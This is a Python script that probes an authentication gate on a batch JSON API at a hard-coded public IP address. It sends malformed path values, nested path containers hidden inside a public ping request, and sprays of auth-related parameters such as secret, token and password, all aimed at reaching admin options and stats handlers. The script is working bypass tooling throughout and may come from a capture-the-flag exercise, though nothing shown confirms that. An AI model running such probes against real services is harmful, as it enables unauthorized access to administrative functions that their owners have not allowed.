# -*- coding: utf-8 -*-
"""Probe: array/typed path to skip auth gate; nested param containers on admin handlers."""
import json, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
API = "/lp-json/lp/v2"
ADM = API + "/admin/options"
STA = API + "/admin/stats"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"})


def batch(reqs, label=""):
    r = S.post(BASE + API + "/batch", json={"requests": reqs}, timeout=25)
    ct = r.headers.get("Content-Type", "")
    try:
        j = r.json()
    except Exception:
        print("%-36s %s RAW %s" % (label, r.status_code, " ".join(r.text.split())[:400]))
        return None
    print("%-36s %s %s" % (label, r.status_code, json.dumps(j, ensure_ascii=False)[:400]))
    return j


print("=== typed path")
batch([{"path": [ADM]}], "path=[ADM]")
batch([{"path": [ADM, "x"]}], "path=[ADM,x]")
batch([{"path": {"0": ADM}}], "path={0:ADM}")
batch([{"path": ADM, "path": [ADM]}], "dup last=array")
batch([{"path": [ADM], "path": ADM}], "dup last=string")
batch([{"path": None}], "path=null")
batch([{"path": 0}], "path=0")
batch([{"path": True}], "path=true")

print()
print("=== nested containers holding admin path inside a public path request")
batch([{"path": API + "/ping?echo=x", "params": {"path": ADM}}], "ping + params.path")
batch([{"path": API + "/ping?echo=x", "body": {"path": ADM}}], "ping + body.path")
batch([{"path": API + "/ping?echo=x", "request": {"path": ADM}}], "ping + request.path")
batch([{"path": API + "/ping?echo=x", "url": ADM}], "ping + url")

print()
print("=== admin handler with body/params spray")
for key in ("secret", "auth", "token", "admin", "internal", "user", "password"):
    batch([{"path": ADM, "body": {key: "1"}}], "body." + key)
    batch([{"path": ADM, "params": {key: "1"}}], "params." + key)
    batch([{"path": ADM, "query": {key: "1"}}], "query." + key)

print()
print("=== admin handler via POST method")
batch([{"path": ADM, "method": "POST"}], "POST ADM")
batch([{"path": ADM, "method": "POST", "body": {"secret": "1"}}], "POST ADM body secret")
batch([{"path": STA, "method": "POST", "body": {"secret": "1"}}], "POST STA body secret")
